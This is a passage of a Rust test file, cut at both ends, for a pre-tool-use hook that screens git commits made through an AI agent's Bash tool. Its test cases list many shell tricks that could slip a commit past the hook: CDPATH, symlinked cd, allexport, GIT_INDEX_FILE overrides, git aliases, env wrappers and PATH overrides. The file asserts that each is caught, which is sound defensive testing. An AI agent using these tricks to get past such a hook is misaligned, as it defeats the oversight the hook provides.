        assert_eq!(cx_v["hookSpecificOutput"]["permissionDecision"], "deny");

        // Non-commit git commands must STILL ALLOW with inherited GIT_* env!
        assert!(
            parse_decision(&run_ag(
                &home,
                &strict_repo,
                "pre-tool-use",
                &ag_commit_payload(&strict_repo, "git status"),
                &[(k, v)],
            ))
            .is_none(),
            "inherited {k} must not break non-commit git status"
        );
    }
}

#[test]
fn terra_r15_if_else_cd_cdpath_allexport_and_configured_git_alias() {
    let tmp = TempDir::new().expect("tempdir");
    let home = tmp.path().join("home");
    fs::create_dir_all(&home).unwrap();

    let clean_repo = tmp.path().join("clean-repo");
    let dirty_parent = tmp.path().join("dirty-parent");
    let dirty_repo = dirty_parent.join("repo");
    let clean_sub = clean_repo.join("repo");
    let open_repo = tmp.path().join("open-repo");

    for (dir, is_strict) in [
        (&clean_repo, false),
        (&dirty_repo, true),
        (&clean_sub, false),
        (&open_repo, false),
    ] {
        fs::create_dir_all(dir.join("src")).unwrap();
        if is_strict {
            fs::create_dir_all(dir.join(".myelum")).unwrap();
            fs::write(dir.join(".myelum/guard-strict"), "").unwrap();
        }
        run_git_checked(dir, &["init", "-q"]);
        run_git_checked(dir, &["config", "user.email", "t@example.test"]);
        run_git_checked(dir, &["config", "user.name", "Test"]);
        fs::write(dir.join("src/lib.rs"), "pub fn ok() -> i32 { 1 }\n").unwrap();
        run_git_checked(dir, &["add", "src/lib.rs"]);
        run_git_checked(dir, &["commit", "-q", "-m", "init"]);
    }
    fs::write(
        dirty_repo.join("src/lib.rs"),
        "pub fn ok() -> i32 { Some(1).unwrap() }\n",
    )
    .unwrap();

    // 1. `if`/`elif`/`else` must carry condition-failure directory changes into `else`/`elif`/after `fi`.
    let dirty_s = dirty_repo.display();
    let clean_s = clean_repo.display();
    for cmd in [
        format!("if cd {dirty_s} && false\nthen :\nelse git commit -am x\nfi"),
        format!("if cd {dirty_s} && false; then :; else git commit -am x; fi"),
        format!("if false; then :; elif cd {dirty_s} && false; then :; else git commit -am x; fi"),
        format!("if cd {dirty_s} && false; then cd {clean_s}; fi && git commit -am x"),
        format!("if ! cd {dirty_s}; then :; else git commit -am x; fi"),
    ] {
        let (dec, reason) = parse_decision(&run_ag(
            &home,
            &clean_repo,
            "pre-tool-use",
            &ag_commit_payload(&clean_repo, &cmd),
            &[],
        ))
        .unwrap_or_else(|| panic!("if-condition cd must carry into else/elif/fi: {cmd}"));
        assert_eq!(dec, "deny", "cmd={cmd}");
        assert!(reason.contains("store_unwrap"), "cmd={cmd} reason={reason}");
    }
    // Control: `if cd /clean; then git commit -am ok; else :; fi` from dirty_repo runs only in clean_repo.
    assert!(
        parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(
                &dirty_repo,
                &format!("if cd {clean_s}; then git commit -am ok; else :; fi")
            ),
            &[],
        ))
        .is_none(),
        "then-branch after cd /clean must allow"
    );

    // 2. `CDPATH` (inline, assignment-only, exported, or inherited) can redirect relative `cd`.
    let dp_s = dirty_parent.display();
    for (cmd, env_extra) in [
        (format!("CDPATH={dp_s} cd repo && git commit -am x"), vec![]),
        (
            format!("CDPATH={dp_s}\ncd repo && git commit -am x"),
            vec![],
        ),
        (
            format!("export CDPATH={dp_s} && cd repo && git commit -am x"),
            vec![],
        ),
        (
            "cd repo && git commit -am x".to_owned(),
            vec![("CDPATH", dirty_parent.to_str().unwrap())],
        ),
    ] {
        let (dec, _) = parse_decision(&run_ag(
            &home,
            &clean_repo,
            "pre-tool-use",
            &ag_commit_payload(&clean_repo, &cmd),
            &env_extra,
        ))
        .unwrap_or_else(|| panic!("CDPATH relative cd must not allow silently: {cmd}"));
        assert_eq!(dec, "ask", "open repo CDPATH commit should ask: cmd={cmd}");

        let cx_out = run_codex(
            &home,
            &clean_repo,
            "pre-tool-use",
            &json!({
                "cwd": clean_repo.to_str().unwrap(),
                "tool_name": "Bash",
                "tool_input": { "command": cmd }
            }),
            &env_extra,
        );
        let cx_v: Value = serde_json::from_slice(&cx_out.stdout)
            .unwrap_or_else(|e| panic!("Codex must deny CDPATH relative cd ({cmd}): {e}"));
        assert_eq!(cx_v["hookSpecificOutput"]["permissionDecision"], "deny");
    }
    // Control: absolute path and `./repo` are exempt from CDPATH; empty CDPATH is ignored.
    for (cmd, env_extra) in [
        (
            format!("cd {clean_s} && git commit -am ok"),
            vec![("CDPATH", dirty_parent.to_str().unwrap())],
        ),
        (
            "cd ./repo && git commit -am ok".to_owned(),
            vec![("CDPATH", dirty_parent.to_str().unwrap())],
        ),
        (
            "cd repo && git commit -am ok".to_owned(),
            vec![("CDPATH", "")],
        ),
    ] {
        assert!(
            parse_decision(&run_ag(
                &home,
                &clean_repo,
                "pre-tool-use",
                &ag_commit_payload(&clean_repo, &cmd),
                &env_extra,
            ))
            .is_none(),
            "CDPATH-exempt cd must allow: {cmd}"
        );
    }

    // 3. `set -a` / `set -o allexport` + assignment-only Git env overrides & bare `HOME=...`!
    let alt_idx = tmp.path().join("r15-alt.index");
    let alt_s = alt_idx.display();
    for cmd in [
        format!("set -a\nGIT_INDEX_FILE={alt_s}\ngit commit -m x"),
        format!("set -o allexport && GIT_INDEX_FILE={alt_s} && git commit -m x"),
        format!("HOME={alt_s}\ngit commit -m x"),
        format!("K=GIT_INDEX_FILE && export \"$K={alt_s}\" && git commit -m x"),
    ] {
        let (sdec, _) = parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(&dirty_repo, &cmd),
            &[],
        ))
        .unwrap_or_else(|| panic!("strict AG must deny allexport/assign override: {cmd}"));
        assert_eq!(sdec, "deny", "cmd={cmd}");

        let (odec, _) = parse_decision(&run_ag(
            &home,
            &open_repo,
            "pre-tool-use",
            &ag_commit_payload(&open_repo, &cmd),
            &[],
        ))
        .unwrap_or_else(|| panic!("open AG must ask on allexport/assign override: {cmd}"));
        assert_eq!(odec, "ask", "cmd={cmd}");
    }
    // Control: benign variable assignment and subshell-scoped override must still allow!
    for benign in [
        "set -euo pipefail && MSG=ok && git commit -m \"$MSG\"",
        "export MSG=\"$VAL\" && git commit -m \"$MSG\"",
        "(set -a; GIT_INDEX_FILE=/tmp/alt) && git commit -m ok",
    ] {
        assert!(
            parse_decision(&run_ag(
                &home,
                &clean_repo,
                "pre-tool-use",
                &ag_commit_payload(&clean_repo, benign),
                &[],
            ))
            .is_none(),
            "benign assignment/subshell must allow: {benign}"
        );
    }

    // 4. Configured Git aliases (e.g., repo `.git/config` `alias.ci = commit`) cannot bypass screening!
    run_git_checked(&dirty_repo, &["config", "alias.ci", "commit"]);
    run_git_checked(&open_repo, &["config", "alias.ci", "commit"]);
    let (alias_strict_dec, _) = parse_decision(&run_ag(
        &home,
        &dirty_repo,
        "pre-tool-use",
        &ag_commit_payload(&dirty_repo, "git ci -am x"),
        &[],
    ))
    .expect("strict AG must deny non-builtin git alias subcommand");
    assert_eq!(alias_strict_dec, "deny");

    let (alias_open_dec, _) = parse_decision(&run_ag(
        &home,
        &open_repo,
        "pre-tool-use",
        &ag_commit_payload(&open_repo, "git ci -am x"),
        &[],
    ))
    .expect("open AG must ask on non-builtin git alias subcommand");
    assert_eq!(alias_open_dec, "ask");

    let cx_alias = run_codex(
        &home,
        &open_repo,
        "pre-tool-use",
        &json!({
            "cwd": open_repo.to_str().unwrap(),
            "tool_name": "Bash",
            "tool_input": { "command": "git ci -am x" }
        }),
        &[],
    );
    let cx_alias_v: Value =
        serde_json::from_slice(&cx_alias.stdout).expect("Codex must deny non-builtin git alias");
    assert_eq!(
        cx_alias_v["hookSpecificOutput"]["permissionDecision"],
        "deny"
    );

    // Control: known non-commit Git builtins must still allow cleanly!
    for benign in [
        "git status",
        "git diff --stat",
        "git log -n 3",
        "git rev-parse --show-toplevel",
        "git check-ignore -q src/lib.rs",
        "git submodule status",
        "git help commit",
    ] {
        assert!(
            parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(&dirty_repo, benign),
                &[],
            ))
            .is_none(),
            "known non-commit git builtin must allow: {benign}"
        );
    }
}

#[test]
fn terra_r16_argv_wrappers_symlink_cd_redir_param_and_live_git_builtins() {
    let tmp = TempDir::new().expect("tempdir");
    let home = tmp.path().join("home");
    fs::create_dir_all(&home).unwrap();

    let clean_repo = tmp.path().join("clean-repo");
    let dirty_parent = tmp.path().join("dirty-parent");
    let dirty_repo = dirty_parent.join("repo");
    let clean_sub_repo = clean_repo.join("repo");
    let open_repo = tmp.path().join("open-repo");

    for (dir, is_strict) in [
        (&clean_repo, false),
        (&dirty_repo, true),
        (&clean_sub_repo, false),
        (&open_repo, false),
    ] {
        fs::create_dir_all(dir.join("src")).unwrap();
        fs::create_dir_all(dir.join("sub")).unwrap();
        if is_strict {
            fs::create_dir_all(dir.join(".myelum")).unwrap();
            fs::write(dir.join(".myelum/guard-strict"), "").unwrap();
        }
        run_git_checked(dir, &["init", "-q"]);
        run_git_checked(dir, &["config", "user.email", "t@example.test"]);
        run_git_checked(dir, &["config", "user.name", "Test"]);
        fs::write(dir.join("src/lib.rs"), "pub fn ok() -> i32 { 1 }\n").unwrap();
        run_git_checked(dir, &["add", "src/lib.rs"]);
        run_git_checked(dir, &["commit", "-q", "-m", "init"]);
    }
    fs::write(
        dirty_repo.join("src/lib.rs"),
        "pub fn ok() -> i32 { Some(1).unwrap() }\n",
    )
    .unwrap();

    let dirty_s = dirty_repo.to_str().unwrap();
    let clean_s = clean_repo.to_str().unwrap();
    let dp_s = dirty_parent.to_str().unwrap();
    let alt_idx = tmp.path().join("r16-alt.index");
    let alt_s = alt_idx.to_str().unwrap();

    // 1. Shell argv unwrapping must preserve env -C / GIT_* / CDPATH / -i / -u / shell -a!
    let argv_chdir_payload = json!({
        "cwd": clean_s,
        "tool_name": "Bash",
        "tool_input": {
            "cmd": ["env", "-C", dirty_s, "bash", "-c", "git commit -am x"]
        }
    });
    let cx_chdir: Value = serde_json::from_slice(
        &run_codex(&home, &clean_repo, "pre-tool-use", &argv_chdir_payload, &[]).stdout,
    )
    .expect("Codex must deny env -C <dirty> bash -c commit via argv array");
    assert_eq!(cx_chdir["hookSpecificOutput"]["permissionDecision"], "deny");
    assert!(
        cx_chdir["hookSpecificOutput"]["permissionDecisionReason"]
            .as_str()
            .unwrap_or("")
            .contains("store_unwrap")
    );

    for (label, argv_cmd) in [
        (
            "env GIT_INDEX_FILE",
            json!([
                "env",
                format!("GIT_INDEX_FILE={alt_s}"),
                "bash",
                "-lc",
                "git commit -m x"
            ]),
        ),
        (
            "env CDPATH",
            json!([
                "env",
                format!("CDPATH={dp_s}"),
                "bash",
                "-lc",
                "cd repo && git commit -am x"
            ]),
        ),
        (
            "env -i",
            json!(["env", "-i", "bash", "-lc", "git commit -am x"]),
        ),
        (
            "env -u GIT_DIR",
            json!(["env", "-u", "GIT_DIR", "bash", "-lc", "git commit -am x"]),
        ),
        (
            "bash -ac allexport",
            json!([
                "bash",
                "-ac",
                format!("GIT_INDEX_FILE={alt_s}\ngit commit -m x")
            ]),
        ),
    ] {
        let p = json!({
            "cwd": clean_s,
            "tool_name": "Bash",
            "tool_input": { "cmd": argv_cmd }
        });
        let cx_v: Value =
            serde_json::from_slice(&run_codex(&home, &clean_repo, "pre-tool-use", &p, &[]).stdout)
                .unwrap_or_else(|e| panic!("Codex must deny argv wrapper ({label}): {e}"));
        assert_eq!(
            cx_v["hookSpecificOutput"]["permissionDecision"], "deny",
            "label={label}"
        );
    }
    // Plain-string inline shell must also propagate env -C and GIT_INDEX_FILE!
    let (str_dec, str_reason) = parse_decision(&run_ag(
        &home,
        &clean_repo,
        "pre-tool-use",
        &ag_commit_payload(
            &clean_repo,
            &format!("env -C {dirty_s} bash -c 'git commit -am x'"),
        ),
        &[],
    ))
    .expect("string env -C <dirty> bash -c must screen dirty repo");
    assert_eq!(str_dec, "deny");
    assert!(str_reason.contains("store_unwrap"), "reason={str_reason}");

    // Control: benign non-login argv wrappers still allow!
    for benign_argv in [
        json!(["env", "FOO=1", "bash", "-c", "git status"]),
        json!(["env", "-C", clean_s, "bash", "-c", "git commit -am ok"]),
    ] {
        let p = json!({
            "cwd": dirty_s,
            "tool_name": "Bash",
            "tool_input": { "cmd": benign_argv }
        });
        let out = run_codex(&home, &dirty_repo, "pre-tool-use", &p, &[]);
        assert!(
            out.stdout.is_empty(),
            "benign argv must allow: {benign_argv} got={}",
            String::from_utf8_lossy(&out.stdout)
        );
    }

    // 2. Logical vs physical `cd` across symlinks!
    #[cfg(unix)]
    {
        use std::os::unix::fs::symlink;
        symlink(clean_repo.join("sub"), dirty_repo.join("link_to_clean_sub")).unwrap();
        symlink(dirty_repo.join("sub"), clean_repo.join("link_to_dirty_sub")).unwrap();

        // From dirty_repo: logical `cd link_to_clean_sub && cd ..` stays in dirty_repo!
        for cmd in [
            "cd link_to_clean_sub && cd .. && git commit -am x",
            "cd link_to_clean_sub/.. && git commit -am x",
            "cd link_to_clean_sub && cd -PL .. && git commit -am x",
        ] {
            let (dec, reason) = parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(&dirty_repo, cmd),
                &[],
            ))
            .unwrap_or_else(|| panic!("logical cd .. from symlink must screen dirty_repo: {cmd}"));
            assert_eq!(dec, "deny", "cmd={cmd}");
            assert!(reason.contains("store_unwrap"), "cmd={cmd} reason={reason}");
        }

        // From clean_repo: physical `cd -P ..`, `set -P`, `git -C ..`, `env -C ..` reach dirty_repo!
        for cmd in [
            "cd link_to_dirty_sub && cd -P .. && git commit -am x",
            "cd -P link_to_dirty_sub && cd .. && git commit -am x",
            "set -P && cd link_to_dirty_sub && cd .. && git commit -am x",
            "cd link_to_dirty_sub && git -C .. commit -am x",
            "cd link_to_dirty_sub && env -C .. git commit -am x",
            "env -C link_to_dirty_sub bash -c 'cd .. && git commit -am x'",
        ] {
            let (dec, reason) = parse_decision(&run_ag(
                &home,
                &clean_repo,
                "pre-tool-use",
                &ag_commit_payload(&clean_repo, cmd),
                &[],
            ))
            .unwrap_or_else(|| {
                panic!("physical traversal from symlink must screen dirty_repo: {cmd}")
            });
            assert_eq!(dec, "deny", "cmd={cmd}");
            assert!(reason.contains("store_unwrap"), "cmd={cmd} reason={reason}");
        }

        // Symlinked initial cwd (`dirty_repo/link_to_clean_sub`): `cd ..` must still catch dirty_repo!
        let sym_cwd = dirty_repo.join("link_to_clean_sub");
        let (sym_dec, sym_reason) = parse_decision(&run_ag(
            &home,
            &sym_cwd,
            "pre-tool-use",
            &ag_commit_payload(&sym_cwd, "cd .. && git commit -am x"),
            &[],
        ))
        .expect("cd .. from symlinked initial cwd must screen dirty_repo");
        assert_eq!(sym_dec, "deny");
        assert!(sym_reason.contains("store_unwrap"), "reason={sym_reason}");

        // Controls: logical `cd ..` returning to clean_repo and physical `cd -P ..` reaching clean_repo allow!
        assert!(
            parse_decision(&run_ag(
                &home,
                &clean_repo,
                "pre-tool-use",
                &ag_commit_payload(
                    &clean_repo,
                    "cd link_to_dirty_sub && cd .. && git commit -am ok"
                ),
                &[],
            ))
            .is_none(),
            "logical cd .. back into clean_repo must allow"
        );
        assert!(
            parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(
                    &dirty_repo,
                    "cd link_to_clean_sub && cd -P .. && git commit -am ok",
                ),
                &[],
            ))
            .is_none(),
            "physical cd -P .. into clean_repo must allow"
        );
    }

    // 3. Parameter assignments inside redirection targets (output, bare, input, nested, named fd, prefix)!
    let out_tmp = tmp.path().join("redir-sink");
    let _ = &out_tmp;
    for cmd in [
        format!("echo ok > \"${{CDPATH:={dp_s}}}\" && cd repo && git commit -am x"),
        format!("> \"${{CDPATH:={dp_s}}}\" && cd repo && git commit -am x"),
        format!("cat < \"${{CDPATH:={dp_s}}}/README.md\" && cd repo && git commit -am x"),
        format!("echo ok > \"${{A:-${{CDPATH:={dp_s}}}}}\" && cd repo && git commit -am x"),
        format!("FOO=\"${{CDPATH:={dp_s}}}\" && cd repo && git commit -am x"),
        "{CDPATH}>/dev/null && cd repo && git commit -am x".to_owned(),
    ] {
        let (dec, _) = parse_decision(&run_ag(
            &home,
            &clean_repo,
            "pre-tool-use",
            &ag_commit_payload(&clean_repo, &cmd),
            &[],
        ))
        .unwrap_or_else(|| panic!("AG must not allow redirection CDPATH assign: {cmd}"));
        assert_eq!(dec, "ask", "open repo should ask: cmd={cmd}");

        let cx_v: Value = serde_json::from_slice(
            &run_codex(
                &home,
                &clean_repo,
                "pre-tool-use",
                &json!({
                    "cwd": clean_s,
                    "tool_name": "Bash",
                    "tool_input": { "command": cmd }
                }),
                &[],
            )
            .stdout,
        )
        .unwrap_or_else(|e| panic!("Codex must deny redirection CDPATH assign ({cmd}): {e}"));
        assert_eq!(cx_v["hookSpecificOutput"]["permissionDecision"], "deny");
    }
    for cmd in [
        format!("echo ok > \"${{GIT_INDEX_FILE:={alt_s}}}\" && git commit -m x"),
        format!("git commit -m x > \"${{GIT_INDEX_FILE:={alt_s}}}\""),
        "echo ok > \"$((GIT_ICASE_PATHSPECS=1))\" && git commit -m x".to_owned(),
    ] {
        let (dec, _) = parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(&dirty_repo, &cmd),
            &[],
        ))
        .unwrap_or_else(|| panic!("strict AG must deny redir GIT_* assign: {cmd}"));
        assert_eq!(dec, "deny", "cmd={cmd}");
    }
    // Controls: benign redirections & single-quoted or non-assigning `${VAR:-...}` still allow!
    for benign in [
        "echo ok > /dev/null && cd repo && git commit -am ok".to_owned(),
        format!("echo '${{CDPATH:={dp_s}}}' > /dev/null && cd repo && git commit -am ok"),
        format!("echo \"${{CDPATH:-{dp_s}}}\" > /dev/null && cd repo && git commit -am ok"),
    ] {
        assert!(
            parse_decision(&run_ag(
                &home,
                &clean_repo,
                "pre-tool-use",
                &ag_commit_payload(&clean_repo, &benign),
                &[],
            ))
            .is_none(),
            "benign redir/param command must allow: {benign}"
        );
    }

    // 4. Live `git --list-cmds=builtins` across Git versions + fail closed!
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        run_git_checked(&dirty_repo, &["config", "alias.backfill", "commit"]);
        run_git_checked(&open_repo, &["config", "alias.backfill", "commit"]);

        let old_git_dir = tmp.path().join("old-git-bin");
        fs::create_dir_all(&old_git_dir).unwrap();
        let old_git = old_git_dir.join("git");
        fs::write(
            &old_git,
            "#!/bin/sh\nif [ \"$1\" = \"--list-cmds=builtins\" ]; then\n  printf 'status\\ndiff\\nlog\\n'\n  exit 0\nfi\nexit 1\n",
        )
        .unwrap();
        fs::set_permissions(&old_git, fs::Permissions::from_mode(0o755)).unwrap();

        let base_path = std::env::var("PATH").unwrap_or_default();
        let old_path = format!("{}:{base_path}", old_git_dir.display());

        // Under older Git (without `backfill` builtin), `git backfill -am x` MUST fail closed!
        let (old_strict_dec, _) = parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(&dirty_repo, "git backfill -am x"),
            &[("PATH", &old_path)],
        ))
        .expect("older Git without backfill builtin must deny in strict repo");
        assert_eq!(old_strict_dec, "deny");

        let (old_open_dec, _) = parse_decision(&run_ag(
            &home,
            &open_repo,
            "pre-tool-use",
            &ag_commit_payload(&open_repo, "git backfill -am x"),
            &[("PATH", &old_path)],
        ))
        .expect("older Git without backfill builtin must ask in open repo");
        assert_eq!(old_open_dec, "ask");

        // `git status` IS in older Git's builtins -> still allows!
        assert!(
            parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(&dirty_repo, "git status"),
                &[("PATH", &old_path)],
            ))
            .is_none(),
            "builtin listed by older Git must allow"
        );

        // Explicit path to a different git binary (`/old-git-bin/git backfill`) must fail closed!
        let (alt_bin_dec, _) = parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(
                &dirty_repo,
                &format!("{} backfill -am x", old_git.display()),
            ),
            &[],
        ))
        .expect("explicit non-PATH git binary must fail closed");
        assert_eq!(alt_bin_dec, "deny");

        // Failing `--list-cmds=builtins` (Git < 2.18) must fail closed even on `git status`!
        let ancient_git_dir = tmp.path().join("ancient-git-bin");
        fs::create_dir_all(&ancient_git_dir).unwrap();
        let ancient_git = ancient_git_dir.join("git");
        fs::write(&ancient_git, "#!/bin/sh\nexit 129\n").unwrap();
        fs::set_permissions(&ancient_git, fs::Permissions::from_mode(0o755)).unwrap();
        let ancient_path = format!("{}:{base_path}", ancient_git_dir.display());

        let (anc_dec, _) = parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(&dirty_repo, "git status"),
            &[("PATH", &ancient_path)],
        ))
        .expect("failing git --list-cmds=builtins must fail closed");
        assert_eq!(anc_dec, "deny");

        // `git for-each-repo` can invoke `commit` and must never be treated as a safe non-commit builtin!
        let (fer_dec, _) = parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(
                &dirty_repo,
                "git for-each-repo --config=foo.bar commit -am x",
            ),
            &[],
        ))
        .expect("git for-each-repo must fail closed in strict repo");
        assert_eq!(fer_dec, "deny");
    }
}

#[test]
fn terra_r17_conditional_cd_mode_inline_shell_and_path_override() {
    let tmp = TempDir::new().expect("tempdir");
    let home = tmp.path().join("home");
    fs::create_dir_all(&home).unwrap();

    let clean_repo = tmp.path().join("clean-repo");
    let dirty_repo = tmp.path().join("dirty-repo");
    let open_repo = tmp.path().join("open-repo");

    for (dir, is_strict) in [
        (&clean_repo, false),
        (&dirty_repo, true),
        (&open_repo, false),
    ] {
        fs::create_dir_all(dir.join("src")).unwrap();
        fs::create_dir_all(dir.join("sub")).unwrap();
        if is_strict {
            fs::create_dir_all(dir.join(".myelum")).unwrap();
            fs::write(dir.join(".myelum/guard-strict"), "").unwrap();
        }
        run_git_checked(dir, &["init", "-q"]);
        run_git_checked(dir, &["config", "user.email", "t@example.test"]);
        run_git_checked(dir, &["config", "user.name", "Test"]);
        fs::write(dir.join("src/lib.rs"), "pub fn ok() -> i32 { 1 }\n").unwrap();
        run_git_checked(dir, &["add", "src/lib.rs"]);
        run_git_checked(dir, &["commit", "-q", "-m", "init"]);
    }
    fs::write(
        dirty_repo.join("src/lib.rs"),
        "pub fn ok() -> i32 { Some(1).unwrap() }\n",
    )
    .unwrap();

    #[cfg(unix)]
    {
        use std::os::unix::fs::{PermissionsExt, symlink};
        symlink(clean_repo.join("sub"), dirty_repo.join("link_to_clean_sub")).unwrap();
        symlink(dirty_repo.join("sub"), clean_repo.join("link_to_dirty_sub")).unwrap();

        // 1. Conditional shell option changes (`set -P`, `set +P`, `shopt`, `setopt`, `if`, `{ ... }`, loops)!
        for cmd in [
            "false && set -P\ncd link_to_clean_sub && cd .. && git commit -am x",
            "true || set -P && cd link_to_clean_sub && cd .. && git commit -am x",
            "if false; then set -P; fi\ncd link_to_clean_sub && cd .. && git commit -am x",
            "if false; then set -P; else cd link_to_clean_sub && cd .. && git commit -am x; fi",
            "false && { true\nset -P; }\ncd link_to_clean_sub && cd .. && git commit -am x",
            "(set -P) && cd link_to_clean_sub && cd .. && git commit -am x",
            "set -P || cd link_to_clean_sub && cd .. && git commit -am x",
            "false && shopt -os physical\ncd link_to_clean_sub && cd .. && git commit -am x",
            "false && setopt chase_links\ncd link_to_clean_sub && cd .. && git commit -am x",
        ] {
            let (dec, reason) = parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(&dirty_repo, cmd),
                &[],
            ))
            .unwrap_or_else(|| panic!("conditional set -P must still screen dirty_repo: {cmd}"));
            assert_eq!(dec, "deny", "cmd={cmd}");
            assert!(reason.contains("store_unwrap"), "cmd={cmd} reason={reason}");
        }

        for cmd in [
            "set -P && true || set +P && cd link_to_dirty_sub && cd .. && git commit -am x",
            "set -P && false && set +P\ncd link_to_dirty_sub && cd .. && git commit -am x",
            "set -P && if false; then set +P; fi\ncd link_to_dirty_sub && cd .. && git commit -am x",
            "for x in 1 2; do (cd link_to_dirty_sub && cd .. && git commit -am x); set -P; done",
            "set -eo physical && cd link_to_dirty_sub && cd .. && git commit -am x",
        ] {
            let (dec, reason) = parse_decision(&run_ag(
                &home,
                &clean_repo,
                "pre-tool-use",
                &ag_commit_payload(&clean_repo, cmd),
                &[],
            ))
            .unwrap_or_else(|| {
                panic!("conditional set +P / loop / set -eo physical must screen dirty_repo: {cmd}")
            });
            assert_eq!(dec, "deny", "cmd={cmd}");
            assert!(reason.contains("store_unwrap"), "cmd={cmd} reason={reason}");
        }

        // Controls for unconditional `set -P` / `set +P`
        for (dir, cmd) in [
            (
                &dirty_repo,
                "set -P && cd link_to_clean_sub && cd .. && git commit -am ok",
            ),
            (
                &clean_repo,
                "set -P && set +P && cd link_to_dirty_sub && cd .. && git commit -am ok",
            ),
        ] {
            assert!(
                parse_decision(&run_ag(
                    &home,
                    dir,
                    "pre-tool-use",
                    &ag_commit_payload(dir, cmd),
                    &[],
                ))
                .is_none(),
                "unconditional set -P/+P control must allow: {cmd}"
            );
        }

        // 2. Inline shell (`bash`/`sh`/`zsh -c`) must NOT inherit parent `set -P` unless `-P` or exported `SHELLOPTS`!
        for cmd in [
            "set -P && bash -c 'cd link_to_clean_sub && cd .. && git commit -am x'",
            "set -P && sh -c 'cd link_to_clean_sub && cd .. && git commit -am x'",
            "set -P && zsh -f --no-globalrcs -c 'cd link_to_clean_sub && cd .. && git commit -am x'",
        ] {
            let (dec, reason) = parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(&dirty_repo, cmd),
                &[],
            ))
            .unwrap_or_else(|| {
                panic!("inline shell must start logical and screen dirty_repo: {cmd}")
            });
            assert_eq!(dec, "deny", "cmd={cmd}");
            assert!(reason.contains("store_unwrap"), "cmd={cmd} reason={reason}");
        }

        // Inline shell with explicit `-P`/`-o physical` or exported `SHELLOPTS` reaches dirty_repo from clean_repo!
        for (cmd, extra_env) in [
            (
                "set -P && bash -Pc 'cd link_to_dirty_sub && cd .. && git commit -am x'",
                &[][..],
            ),
            (
                "bash -o physical -c 'cd link_to_dirty_sub && cd .. && git commit -am x'",
                &[][..],
            ),
            (
                "set -P && bash -c 'cd link_to_dirty_sub && cd .. && git commit -am x'",
                &[("SHELLOPTS", "braceexpand")][..],
            ),
            (
                "bash -c 'cd link_to_dirty_sub && cd .. && git commit -am x'",
                &[("SHELLOPTS", "physical")][..],
            ),
            (
                "bash +P -c 'cd link_to_dirty_sub && cd .. && git commit -am x'",
                &[("SHELLOPTS", "physical")][..],
            ),
            (
                "export SHELLOPTS && set -P && bash -c 'cd link_to_dirty_sub && cd .. && git commit -am x'",
                &[][..],
            ),
        ] {
            let (dec, reason) = parse_decision(&run_ag(
                &home,
                &clean_repo,
                "pre-tool-use",
                &ag_commit_payload(&clean_repo, cmd),
                extra_env,
            ))
            .unwrap_or_else(|| {
                panic!("inline shell with -P or exported SHELLOPTS must screen dirty_repo: {cmd}")
            });
            assert_eq!(dec, "deny", "cmd={cmd}");
            assert!(reason.contains("store_unwrap"), "cmd={cmd} reason={reason}");
        }

        // Inline shell controls: without exported SHELLOPTS, `set -P && bash -c` stays logical in clean_repo;
        // and `bash -Pc` goes physical into clean_repo from dirty_repo!
        for (dir, cmd) in [
            (
                &clean_repo,
                "set -P && bash -c 'cd link_to_dirty_sub && cd .. && git commit -am ok'",
            ),
            (
                &dirty_repo,
                "bash -Pc 'cd link_to_clean_sub && cd .. && git commit -am ok'",
            ),
        ] {
            assert!(
                parse_decision(&run_ag(
                    &home,
                    dir,
                    "pre-tool-use",
                    &ag_commit_payload(dir, cmd),
                    &[],
                ))
                .is_none(),
                "inline shell control must allow: {cmd}"
            );
        }

        // 3. Command-local `PATH` / `path` changes must disable live Git builtin matching for bare `git`!
        let new_git_dir = tmp.path().join("new-git-bin");
        let old_git_dir = tmp.path().join("old-git-bin");
        fs::create_dir_all(&new_git_dir).unwrap();
        fs::create_dir_all(&old_git_dir).unwrap();
        let new_git = new_git_dir.join("git");
        let old_git = old_git_dir.join("git");
        fs::write(
            &new_git,
            "#!/bin/sh\nif [ \"$1\" = \"--list-cmds=builtins\" ]; then\n  printf 'status\\ndiff\\nlog\\nbackfill\\n'\n  exit 0\nfi\nexit 1\n",
        )
        .unwrap();
        fs::write(
            &old_git,
            "#!/bin/sh\nif [ \"$1\" = \"--list-cmds=builtins\" ]; then\n  printf 'status\\ndiff\\nlog\\n'\n  exit 0\nfi\nexit 1\n",
        )
        .unwrap();
        fs::set_permissions(&new_git, fs::Permissions::from_mode(0o755)).unwrap();
        fs::set_permissions(&old_git, fs::Permissions::from_mode(0o755)).unwrap();

        let base_path = std::env::var("PATH").unwrap_or_default();
        let new_path = format!("{}:{base_path}", new_git_dir.display());
        let old_dir_s = old_git_dir.to_str().unwrap();
        let old_git_s = old_git.to_str().unwrap();
        let new_git_s = new_git.to_str().unwrap();
        let dirty_s = dirty_repo.to_str().unwrap();
        let open_s = open_repo.to_str().unwrap();

        for cmd in [
            format!("PATH={old_dir_s}:$PATH git backfill -am x"),
            format!("path={old_dir_s} git backfill -am x"),
            format!("PATH={old_dir_s}:$PATH\ngit backfill -am x"),
            format!("PATH+=:{old_dir_s}\ngit backfill -am x"),
            format!("path=({old_dir_s} $path)\ngit backfill -am x"),
            format!("export PATH={old_dir_s}:$PATH && git backfill -am x"),
            "unset PATH && git backfill -am x".to_owned(),
            format!("declare PATH={old_dir_s} && git backfill -am x"),
            format!("printf -v PATH %s {old_dir_s} && git backfill -am x"),
